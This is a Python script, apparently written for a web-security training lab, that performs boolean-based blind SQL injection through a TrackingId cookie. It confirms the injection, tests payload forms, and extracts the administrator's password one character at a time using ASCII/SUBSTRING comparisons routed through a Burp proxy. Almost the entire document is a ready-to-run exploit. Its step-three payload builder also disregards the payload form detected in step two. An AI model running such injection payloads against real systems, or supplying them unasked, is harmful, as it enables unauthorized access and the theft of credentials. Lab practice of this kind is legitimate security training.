# Make sure to set the LAB_URL, TRACKING_ID, and SESSION_COOKIE variables before running this script. The script will attempt to perform a blind SQL injection attack to extract the administrator's password from the target application.
# And also ensure that you have a proxy (like Burp Suite) running on localhost:8080 to intercept and analyze the requests if needed.

#!/usr/bin/env python3
import sys, time
import requests, urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

PROXIES = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}

LAB_URL        = "Some URL Here"
TRACKING_ID    = "ID Here"
SESSION_COOKIE = "Cookie Here"   # may be empty

S = requests.Session()
S.proxies = PROXIES
S.verify = False

def fetch(cookie_value, send_session=True, retries=3):
    cookies = {'TrackingId': cookie_value}
    if send_session and SESSION_COOKIE:
        cookies['session'] = SESSION_COOKIE
    for attempt in range(retries):
        try:
            return S.get(LAB_URL, cookies=cookies, timeout=15)
        except requests.exceptions.RequestException as e:
            if attempt < retries - 1:
                time.sleep(1.0)
                continue
            print(f"    [!] request error: {e}")
            return None

def body(r):
    return r.text if r is not None else ""

# ------------------------------------------------------------------
# STEP 1: confirm injection works
# ------------------------------------------------------------------
def confirm_injection():
    print("[1] Confirming injection...")
    t = fetch(f"{TRACKING_ID}' AND '1'='1")
    f = fetch(f"{TRACKING_ID}' AND '1'='2")
    if t is None or f is None:
        sys.exit("[!] no response")
    if "Welcome back" in body(t) and "Welcome back" not in body(f):
        print("    [OK] injection confirmed ('Welcome back' differential)")
        return "Welcome back"
    print(f"    [!] no differential (true len={len(body(t))}, false len={len(body(f))})")
    sys.exit(1)

# ------------------------------------------------------------------
# STEP 2: detect which extraction payload form produces a TRUE signal
# ------------------------------------------------------------------
def detect_extraction_form():
    print("[2] Detecting working extraction payload form...")

    # Each form is a function taking (expr) -> payload string appended after TRACKING_ID
    # `expr` is the SQL condition that should be TRUE for a known-true test.
    forms = [
        ("quoted + --",     lambda e: f"' AND (SELECT {e} FROM users WHERE username='administrator')='1'--"),
        ("quoted no --",    lambda e: f"' AND (SELECT {e} FROM users WHERE username='administrator')='1'"),
        ("quoted + #",      lambda e: f"' AND (SELECT {e} FROM users WHERE username='administrator')='1'#"),
        ("quoted + --sp",   lambda e: f"' AND (SELECT {e} FROM users WHERE username='administrator')='1'-- "),
    ]

    # Known-TRUE test: does the administrator row exist?  Use a subquery that
    # returns '1' when true and nothing when false.
    TRUE_EXPR  = "'1'"   # SELECT '1' FROM users WHERE username='administrator'  -> returns '1'
    FALSE_EXPR = "'2'"   # SELECT '2' ...                                     -> returns '2'

    for name, build in forms:
        p_true  = TRACKING_ID + build(TRUE_EXPR)
        p_false = TRACKING_ID + build(FALSE_EXPR)
        r_t = fetch(p_true); time.sleep(0.05)
        r_f = fetch(p_false); time.sleep(0.05)
        t_ok = "Welcome back" in body(r_t)
        f_ok = "Welcome back" in body(r_f)
        print(f"    {name:<16} true={t_ok!s:<5} false={f_ok!s:<5}")
        if t_ok and not f_ok:
            return name, build
    print("    [!] no working extraction form found")
    sys.exit(1)

# ------------------------------------------------------------------
# STEP 3: extract password
# ------------------------------------------------------------------
def extract_password(form_name, build):
    print(f"[3] Extracting password using form: {form_name}")

    # Build a payload that tests ASCII(SUBSTRING(password,pos,1)) = code.
    # We reuse the working form's structure by passing an expression that
    # returns '1' when the comparison is true, else '0'.
    def ascii_payload(pos, code):
        expr = (
            f"(SELECT ASCII(SUBSTRING(password,{pos},1)) "
            f"FROM users WHERE username='administrator')={code}"
        )
        # The form wraps expr as:  ' AND (SELECT <expr> FROM users ...)='1'--
        # That doesn't work for a boolean expr. So build the standard form:
        return (
            f"{TRACKING_ID}' AND {expr}--"
            if form_name.endswith("--") or form_name.endswith("-- ")
            else f"{TRACKING_ID}' AND {expr}"
        )

    password = ""
    for pos in range(1, 21):
        found = None
        for code in range(32, 127):
            p = ascii_payload(pos, code)
            r = fetch(p)
            time.sleep(0.05)
            if "Welcome back" in body(r):
                found = chr(code)
                break
        if found is None:
            print(f"\n    [!] position {pos}: no match")
            password += "?"
        else:
            password += found
            sys.stdout.write(f"\r    {password}")
            sys.stdout.flush()
    print()
    return password

# ------------------------------------------------------------------
def main():
    confirm_injection()
    name, build = detect_extraction_form()
    pw = extract_password(name, build)
    print(f"\n[+] Administrator password: {pw}")

if __name__ == "__main__":
    main()
